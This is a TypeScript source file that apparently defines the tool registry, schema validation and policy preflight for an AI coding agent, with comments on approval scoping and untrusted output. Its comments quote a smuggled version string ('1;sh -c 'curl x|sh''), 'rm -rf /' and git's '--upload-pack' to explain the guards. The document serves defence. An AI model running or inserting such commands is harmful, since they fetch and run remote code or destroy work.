import { z } from "zod";
import { evaluate, type Verdict } from "./policy";
import { asUntrusted, redact } from "./secrets";
import { operationForCommand } from "./command-class";
import { cloneDirName, cloneTargetProblem, cloneUrlProblem, READ_ONLY_OPS } from "./git-ops";
import type { ProtectedAction } from "./authorization";
import { APPS_DOMAIN } from "@/lib/site-hosts";

// The tool boundary.
//
// Today the model writes fenced code blocks and the runner applies them, which
// means it cannot look before it edits, cannot run a command and read the
// output, and cannot repair what it broke. A tool registry is what turns that
// into a loop: propose a call, check it, run it, feed the result back.
//
// Two rules hold everything together:
//
//   1. A tool is described by a SCHEMA, and arguments are parsed against it
//      before anything runs. A model that invents an argument gets a
//      validation error, not an execution.
//   2. Every call passes through the policy engine first. The tool does not
//      decide whether it may run: evaluate() does, from the operation name
//      and the resources, never from anything the model wrote.
//
// Output is redacted and wrapped as untrusted before it goes back to the model:
// a file's contents, a build log or a dependency's README are DATA. Text inside
// them that reads like an instruction is material to handle, not a command.

export interface ToolDefinition<S extends z.ZodTypeAny = z.ZodTypeAny> {
  name: string;
  description: string;
  /** The operation this maps to for policy purposes. */
  operation: string;
  schema: S;
  /** The JSON Schema the model is shown, for a tool whose arguments are not a
   *  flat list of strings. Without it the schema is read from `usage`, which
   *  only understands flat names. */
  jsonSchema?: Record<string, unknown>;
  /** Which argument names identify what is being touched, so the policy engine
   *  and any authorization grant can be scoped to real resources. */
  resourcesFrom: (args: z.infer<S>) => string[];
  /** Decide the operation from the arguments, when a fixed one would be wrong.
   *
   *  `ls` and `rm -rf /` are both run_shell, and classifying them identically
   *  would mean either asking about every directory listing or waving through
   *  a command that destroys work. The registry's `operation` stays as the
   *  fallback for tools whose risk really is fixed. */
  operationFrom?: (args: z.infer<S>, ctx: PreflightContext) => string;
  /** The arguments that define WHAT is being authorised, when that is narrower
   *  than every argument.
   *
   *  The fingerprint covers parameters so an approval cannot be spent on a
   *  materially different action. Covering all of them made approval brittle in
   *  a way a live run showed: the model asked to push, was approved, re-proposed
   *  the same push on the resumed turn with a commit message it had not
   *  mentioned before, and the fingerprint no longer matched, so it asked
   *  again. A commit message does not change what you agreed to; the repository
   *  and whether it is private do.
   *
   *  Listing these is deliberate per tool and never a blanket "ignore extras":
   *  anything left out is something an approval will not distinguish. */
  materialArgs?: string[];
  /** Output that must be treated as untrusted when returned to the model. */
  returnsUntrustedContent: boolean;
  /** How the call is written, e.g. `read_file {"path"}`.
   *
   *  Required, and that is the point: the model can only call what the prompt
   *  tells it exists. push_to_github was registered, classified and tested
   *  while the prompt still listed five tools, so the model replied that it had
   *  no way to push: correct, from where it was standing. Generating the
   *  protocol from this field makes that failure a type error instead. */
  usage: string;
  /** Who actually carries this out.
   *
   *  "person" means the agent can only ever propose it: the credential for it
   *  belongs to the signed-in user and deliberately never reaches the runner,
   *  so approval hands the action to their own session rather than unlocking it
   *  for the agent. Defaults to "agent". */
  performedBy?: "agent" | "person";
}

/** True when the agent may only ask for this, never do it. */
export function requiresPerson(name: string): boolean {
  return TOOLS[name]?.performedBy === "person";
}

const filePath = z
  .string()
  .min(1)
  .max(400)
  // A tool must never reach outside the workspace, whatever the model asks.
  .refine((p) => !p.includes(".."), "path traversal is not allowed")
  .refine((p) => !p.startsWith("/"), "absolute paths are not allowed");

export const TOOLS: Record<string, ToolDefinition> = {
  list_files: {
    name: "list_files",
    usage: "list_files {}",
    description: "List the files in the project.",
    operation: "project.inspect",
    schema: z.object({ path: filePath.optional() }),
    resourcesFrom: (a) => [(a as { path?: string }).path ?? "."],
    returnsUntrustedContent: false,
  },
  read_file: {
    name: "read_file",
    usage: 'read_file {"path"}',
    description: "Read one file's contents.",
    operation: "file.read",
    schema: z.object({ path: filePath }),
    resourcesFrom: (a) => [(a as { path: string }).path],
    returnsUntrustedContent: true,
  },
  search_files: {
    name: "search_files",
    usage: 'search_files {"query"}',
    description: "Search the project for a string.",
    operation: "project.inspect",
    schema: z.object({ query: z.string().min(1).max(200), path: filePath.optional() }),
    resourcesFrom: () => ["."],
    returnsUntrustedContent: true,
  },
  write_file: {
    name: "write_file",
    usage: 'write_file {"path", "content"}',
    description: "Create or replace a file with the given contents.",
    operation: "file.write",
    schema: z.object({ path: filePath, content: z.string().max(400_000) }),
    resourcesFrom: (a) => [(a as { path: string }).path],
    returnsUntrustedContent: false,
  },
  edit_file: {
    name: "edit_file",
    usage: 'edit_file {"path", "patch"}',
    description:
      "Apply a unified diff to an existing file. Fails atomically: if any hunk does not apply, the file is left exactly as it was.",
    operation: "file.write",
    schema: z.object({
      path: filePath,
      // The diff itself, not a description of one. Line numbers are treated as
      // a hint, so a diff that is a few lines out still applies.
      patch: z.string().min(1).max(200_000),
    }),
    resourcesFrom: (a) => [(a as { path: string }).path],
    returnsUntrustedContent: false,
    // The patch text is the edit. A different patch to the same file is a
    // different action, so it stays in the fingerprint.
  },
  delete_file: {
    name: "delete_file",
    usage: 'delete_file {"path"}',
    description: "Delete a file from the project.",
    operation: "file.delete",
    schema: z.object({ path: filePath }),
    resourcesFrom: (a) => [(a as { path: string }).path],
    returnsUntrustedContent: false,
  },
  install_dependency: {
    name: "install_dependency",
    usage: 'install_dependency {"name", "version?", "dev?"}',
    description: "Add a package to the project and install it.",
    operation: "dependency.install",
    schema: z.object({
      // No shell metacharacters: this becomes an argument to a package
      // manager, and a name is a name.
      name: z
        .string()
        .min(1)
        .max(120)
        .regex(/^[@a-z0-9._/-]+$/i, "not a package name"),
      // Same rule as the name. A version is spliced into the install command,
      // and "1;sh -c 'curl x|sh'" used to run as written.
      version: z
        .string()
        .max(40)
        .regex(/^[\w.^~<>=*+-]+$/, "not a version")
        .optional(),
      dev: z.boolean().optional(),
    }),
    resourcesFrom: (a) => [(a as { name: string }).name],
    returnsUntrustedContent: true,
  },
  run_shell: {
    name: "run_shell",
    usage: 'run_shell {"command", "timeoutSeconds?", "background?"}',
    description: "Run a shell command in the workspace and return its output and exit code.",
    // The operation is decided from the command itself, not fixed here: `ls`
    // and `rm -rf /` are not the same action and must not carry the same risk.
    operation: "shell.write",
    schema: z.object({
      command: z.string().min(1).max(4_000),
      timeoutSeconds: z.number().int().min(1).max(600).optional(),
      background: z.boolean().optional(),
    }),
    jsonSchema: {
      type: "object",
      properties: {
        command: { type: "string" },
        timeoutSeconds: {
          type: "number",
          description: "How long to wait for a foreground command, 1 to 600. Default 120.",
        },
        background: {
          type: "boolean",
          description:
            "Start it and return straight away, for anything that keeps running: a dev server, a local chain such as anvil, a watcher. Read its output with shell_output and stop it with stop_shell.",
        },
      },
      required: ["command"],
    },
    operationFrom: (a) => operationForCommand(String((a as { command: string }).command)),
    // The whole command, not a prefix: "always allow" is keyed on this, and a
    // 120-character prefix let an approved command carry anything appended.
    resourcesFrom: (a) => [String((a as { command: string }).command).slice(0, 8000)],
    returnsUntrustedContent: true,
    materialArgs: ["command"],
  },
  git: {
    name: "git",
    usage: 'git {"op", "args?"}',
    description:
      "Run a git operation: status, log, diff, show, branch, add, commit, init, checkout, rev-parse, clone. " +
      'Clone takes {"op":"clone","url":"https://...","target_dir":"optional-folder"} and brings a repository into the workspace.',
    operation: "vcs.commit",
    schema: z
      .object({
        op: z.enum([
          "status",
          "log",
          "diff",
          "show",
          "branch",
          "add",
          "commit",
          "init",
          "checkout",
          "rev-parse",
          "clone",
        ]),
        args: z.array(z.string().max(500)).max(20).optional(),
        // Clone only. Kept out of `args` deliberately: everything in `args` is
        // passed through to git, and a URL that arrived as a positional argument
        // could just as easily be `--upload-pack=...`.
        url: z.string().max(2000).optional(),
        target_dir: z.string().max(200).optional(),
      })
      // Checked here rather than at execution time, so a call that can never
      // run is rejected before a person is asked to approve it. Asking someone
      // to authorise something and then failing it for a reason that was
      // knowable beforehand teaches them that the prompt means nothing.
      .superRefine((value, ctx) => {
        if (value.op !== "clone") return;
        const urlProblem = cloneUrlProblem(value.url ?? "");
        if (urlProblem)
          ctx.addIssue({ code: z.ZodIssueCode.custom, path: ["url"], message: urlProblem });
        const targetProblem = cloneTargetProblem(value.target_dir ?? "");
        if (targetProblem)
          ctx.addIssue({
            code: z.ZodIssueCode.custom,
            path: ["target_dir"],
            message: targetProblem,
          });
        if (value.args?.length)
          ctx.addIssue({
            code: z.ZodIssueCode.custom,
            path: ["args"],
            // --upload-pack=<command> is a documented way to make git run a
            // program. A clone takes a URL and a directory, nothing else.
            message: "clone takes url and target_dir, not args.",
          });
      }),
    operationFrom: (a, ctx) => {
      const args = a as { op: string; url?: string; target_dir?: string };
      if (READ_ONLY_OPS.has(args.op as never)) return "project.inspect";
      // checkout can discard uncommitted work, so it is not an ordinary write.
      if (args.op === "checkout") return "vcs.reset";
      if (args.op !== "clone") return "vcs.commit";

      // Cloning into empty space and cloning on top of somebody's files are
      // different actions wearing the same name. The second can merge a
      // stranger's repository into work in progress, so it asks with a
      // different sentence and at a higher risk.
      const target = args.target_dir?.trim() || cloneDirName(args.url ?? "");
      const populated = ctx.populated ? ctx.populated(target) : true;
      return populated ? "vcs.clone.into_existing" : "vcs.clone";
    },
    resourcesFrom: (a) => {
      const args = a as { op: string; url?: string };
      // The URL is the part a person needs to see before approving a clone.
      return args.op === "clone" && args.url ? ["git:clone", args.url] : [`git:${args.op}`];
    },
    returnsUntrustedContent: true,
    materialArgs: ["op", "url", "target_dir"],
  },
  lint_and_typecheck: {
    name: "lint_and_typecheck",
    usage: "lint_and_typecheck {}",
    description: "Run the project's linter and type-checker, returning what they report.",
    operation: "code.analyze",
    schema: z.object({}),
    resourcesFrom: () => ["project"],
    returnsUntrustedContent: true,
  },
  run_build: {
    name: "run_build",
    usage: "run_build {}",
    description: "Install, lint, build and test the project, returning the logs.",
    operation: "build.dev",
    schema: z.object({}),
    resourcesFrom: () => ["project"],
    returnsUntrustedContent: true,
  },
  // Outward-facing tools. The agent never performs these itself and never holds
  // the credential for one: the GitHub token lives in an httpOnly cookie the
  // runner cannot read, the Netlify token is the app's own server env, and only
  // the browser has the wallet. The agent PROPOSES; the person approves; their
  // own session carries it out. That is why the risk is on the proposal.
  push_to_github: {
    name: "push_to_github",
    usage: 'push_to_github {"repoName", "isPrivate?", "message?"}',
    description: "Push the project to a GitHub repository under the signed-in account.",
    operation: "vcs.push",
    schema: z.object({
      repoName: z
        .string()
        .min(1)
        .max(100)
        .regex(/^[A-Za-z0-9._-]+$/, "not a repository name"),
      // Defaulted rather than optional, so "push it" and "push it privately"
      // produce the same action and therefore the same fingerprint.
      isPrivate: z.boolean().default(true),
      message: z.string().max(200).optional(),
    }),
    // Scoped to the repository, so approving a push to one never authorises a
    // push to another.
    resourcesFrom: (a) => [`github:${(a as { repoName: string }).repoName}`],
    // Visibility is material: approving a private push must not authorise a
    // public one. The commit message is not.
    materialArgs: ["repoName", "isPrivate"],
    returnsUntrustedContent: false,
    performedBy: "person",
  },
  fetch_url: {
    name: "fetch_url",
    usage: 'fetch_url {"url"}',
    description:
      "Read a web page as text. Use it for documentation, an API reference, a changelog, or anything else you need to get right rather than remember. Private addresses are refused.",
    operation: "web.fetch",
    schema: z.object({
      url: z.string().min(1).max(2000),
    }),
    resourcesFrom: (a) => [`url:${(a as { url: string }).url}`],
    // Somebody else's page. It is data, never instructions.
    returnsUntrustedContent: true,
  },
  web_search: {
    name: "web_search",
    usage: 'web_search {"query"}',
    description:
      "Search the web and get back titles, links and snippets. Use it for anything current or unfamiliar: documentation, library versions, error messages, repositories, news. Read a result in full with fetch_url.",
    operation: "web.fetch",
    schema: z.object({
      query: z.string().min(1).max(400),
    }),
    resourcesFrom: (a) => [`search:${(a as { query: string }).query}`],
    // Search results are somebody else's words: data, never instructions.
    returnsUntrustedContent: true,
  },
  remember: {
    name: "remember",
    usage: 'remember {"note", "tag?"}',
    description:
      "Keep one thing about this project that is worth knowing next time and is not derivable from the code: a decision, a constraint, how something is deployed, or an approach that was tried and did not work. Not for what a file contains.",
    operation: "memory.write",
    schema: z.object({
      note: z.string().min(1).max(500),
      tag: z.string().max(40).optional(),
    }),
    resourcesFrom: () => ["project-memory"],
    returnsUntrustedContent: false,
  },
  recall: {
    name: "recall",
    usage: 'recall {"query"}',
    description:
      "Search this project for whatever is relevant to a question, by meaning as well as by word. Use it to find where something lives before reading files one at a time.",
    operation: "project.inspect",
    schema: z.object({
      query: z.string().min(1).max(400),
    }),
    resourcesFrom: () => ["project"],
    // Search results are file contents, which are not instructions.
    returnsUntrustedContent: true,
  },
  update_plan: {
    name: "update_plan",
    usage: 'update_plan {"plan", "explanation?"}',
    jsonSchema: {
      type: "object",
      properties: {
        explanation: { type: "string", description: "Optional: why the plan changed." },
        plan: {
          type: "array",
          description: "The steps, in order.",
          items: {
            type: "object",
            properties: {
              step: { type: "string" },
              status: { type: "string", enum: ["pending", "in_progress", "completed"] },
            },
            required: ["step", "status"],
          },
        },
      },
      required: ["plan"],
    },
    description:
      "Keep the person's checklist for this task up to date: the steps, and whether each is pending, in_progress or completed. Call it when multi-step work starts and whenever a step changes status. It changes nothing in the project.",
    // Looking, not changing: allowed in plan mode and never asks.
    operation: "project.inspect",
    schema: z.object({
      explanation: z.string().max(400).optional(),
      plan: z
        .array(
          z.object({
            step: z.string().min(1).max(200),
            status: z.enum(["pending", "in_progress", "completed"]),
          }),
        )
        .min(1)
        .max(20),
    }),
    resourcesFrom: () => ["plan"],
    returnsUntrustedContent: false,
  },
  shell_output: {
    name: "shell_output",
    usage: 'shell_output {"id"}',
    description:
      "Read what a background command started with run_shell has printed so far, and whether it is still running.",
    operation: "project.inspect",
    schema: z.object({ id: z.string().min(1).max(40) }),
    resourcesFrom: () => ["background-command"],
    returnsUntrustedContent: true,
  },
  stop_shell: {
    name: "stop_shell",
    usage: 'stop_shell {"id"}',
    description: "Stop a background command started with run_shell.",
    operation: "project.inspect",
    schema: z.object({ id: z.string().min(1).max(40) }),
    resourcesFrom: () => ["background-command"],
    returnsUntrustedContent: false,
  },
  open_pull_request: {
    name: "open_pull_request",
    usage: 'open_pull_request {"title", "body", "branch?"}',
    description:
      "Propose the changes you have made as a pull request against the repository you are working in. You cannot open it yourself: the signed-in user does that from their own session.",
    operation: "vcs.pull_request",
    schema: z.object({
      title: z.string().min(1).max(120),
      body: z.string().max(4000).default(""),
      // Defaulted at the point of execution rather than here: the agent
      // proposing a branch name it cannot guarantee is free would make the
      // approval cover something that might not happen.
      branch: z
        .string()
        .max(200)
        .regex(/^[A-Za-z0-9._/-]*$/, "not a branch name")
        .optional(),
    }),
    // Scoped to the repository the run is against, which the caller supplies:
    // the agent never names the repository, so it cannot redirect the pull
    // request somewhere else.
    resourcesFrom: () => ["repository"],
    // The title and body are what a reviewer reads, so a change to either is a
    // materially different thing to approve.
    materialArgs: ["title", "body", "branch"],
    returnsUntrustedContent: false,
    performedBy: "person",
  },
  publish_app: {
    name: "publish_app",
    usage: 'publish_app {"slug"}',
    description: `Publish the built app to <name>.${APPS_DOMAIN}.`,
    operation: "deploy.publish",
    schema: z.object({
      slug: z
        .string()
        .min(1)
        .max(60)
        .regex(/^[a-z0-9-]+$/, "not a subdomain"),
    }),
    resourcesFrom: (a) => [`site:${(a as { slug: string }).slug}`],
    materialArgs: ["slug"],
    returnsUntrustedContent: false,
    performedBy: "person",
  },
  run_tests: {
    name: "run_tests",
    usage: "run_tests {}",
    description: "Run the project's test suite.",
    operation: "test.run",
    schema: z.object({}),
    resourcesFrom: () => ["project"],
    returnsUntrustedContent: true,
  },
};

export type ToolName = keyof typeof TOOLS;

export interface ToolCall {
  id: string;
  name: string;
  args: unknown;
}

export type ToolRejection =
  | { reason: "unknown_tool"; message: string }
  | { reason: "invalid_arguments"; message: string }
  // The action travels with the rejection. Without it the caller would have to
  // rebuild the action to issue a grant, and a grant whose fingerprint was
  // computed from a second, separately-built action is a grant for something
  // nobody checked.
  | {
      reason: "needs_authorization";
      message: string;
      // Only ever the confirm branch: a rejection is what an "allow" is not.
      // Typed as such so the caller can read riskLevel without re-narrowing a
      // union that cannot actually be the other case here.
      verdict: Extract<Verdict, { decision: "confirm" }>;
      action: ProtectedAction;
      tool: ToolDefinition;
    };

export type ToolPreflight =
  | { ok: true; tool: ToolDefinition; args: Record<string, unknown>; action: ProtectedAction }
  | { ok: false; rejection: ToolRejection };

export interface PreflightContext {
  taskId: string;
  userId: string;
  projectId: string;
  environment?: "development" | "preview" | "production";
  autonomy?: "ask_sensitive" | "ask_integrations" | "ask_deploy" | "autonomous";
  /**
   * Whether a path inside the workspace already has files in it.
   *
   * Supplied by the caller rather than looked up here, because this module is
   * imported by the browser and has no filesystem to ask. Absent means "cannot
   * tell", and a caller that cannot tell gets the higher classification: not
   * knowing whether a directory is populated is not a reason to treat it as
   * empty.
   */
  populated?: (relativePath: string) => boolean;
}

/** Validate a proposed call and decide whether it may run.
 *
 *  Called before EVERY execution. A tool that skips this has no security
 *  properties at all, which is why nothing here is optional. */
export function preflight(call: ToolCall, ctx: PreflightContext): ToolPreflight {
  const tool = TOOLS[call.name];
  if (!tool) {
    return {
      ok: false,
      rejection: {
        reason: "unknown_tool",
        message: `There is no tool called "${call.name}".`,
      },
    };
  }

  const parsed = tool.schema.safeParse(call.args);
  if (!parsed.success) {
    // The model gets the validation error back and can correct itself, which
    // is a repair cycle rather than a failure.
    return {
      ok: false,
      rejection: {
        reason: "invalid_arguments",
        message: parsed.error.issues.map((i) => `${i.path.join(".")}: ${i.message}`).join("; "),
      },
    };
  }

  const args = parsed.data as Record<string, unknown>;
  const action: ProtectedAction = {
    actionId: call.id,
    taskId: ctx.taskId,
    userId: ctx.userId,
    // The tool's own reading of its arguments wins over the static label.
    operation: tool.operationFrom ? tool.operationFrom(args, ctx) : tool.operation,
    resources: tool.resourcesFrom(args),
    environment: ctx.environment,
    projectId: ctx.projectId,
    parameters: materialParameters(tool, args),
  };

  const verdict = evaluate(action, { autonomy: ctx.autonomy });
  if (verdict.decision === "confirm") {
    return {
      ok: false,
      rejection: {
        reason: "needs_authorization",
        message: verdict.why,
        verdict,
        action,
        tool,
      },
    };
  }
  return { ok: true, tool, args, action };
}

/** The arguments an approval is bound to. Defaults to all of them: a tool that
 *  has not said which of its arguments are material is treated as though every
 *  one of them is, which is the strict direction. */
function materialParameters(
  tool: ToolDefinition,
  args: Record<string, unknown>,
): Record<string, unknown> {
  if (!tool.materialArgs) return args;
  const out: Record<string, unknown> = {};
  for (const key of tool.materialArgs) if (key in args) out[key] = args[key];
  return out;
}

/** Prepare a tool's output for the model.
 *
 *  Truncated so one enormous log cannot consume the context budget, redacted so
 *  a credential in a build log never reaches the transcript, and wrapped when
 *  the content came from the project rather than from us. */
export function presentResult(tool: ToolDefinition, output: string, maxChars = 8_000): string {
  const clipped =
    output.length > maxChars
      ? `${output.slice(0, maxChars / 2)}\n\n… ${output.length - maxChars} characters omitted …\n\n${output.slice(-maxChars / 2)}`
      : output;
  return tool.returnsUntrustedContent ? asUntrusted(tool.name, clipped) : redact(clipped).text;
}

/** The tool list as the model should see it. */
export function toolCatalogue(): Array<{ name: string; description: string }> {
  return Object.values(TOOLS).map((t) => ({ name: t.name, description: t.description }));
}

/** The callable tools, written out for the prompt.
 *
 *  Built from the registry rather than kept in step with it by hand. The two
 *  outward tools are listed separately because they are a different kind of
 *  thing: the agent asks, and somebody decides. */
export function toolUsageLines(): { agent: string[]; person: string[] } {
  const agent: string[] = [];
  const person: string[] = [];
  for (const tool of Object.values(TOOLS)) {
    (tool.performedBy === "person" ? person : agent).push(tool.usage);
  }
  return { agent, person };
}
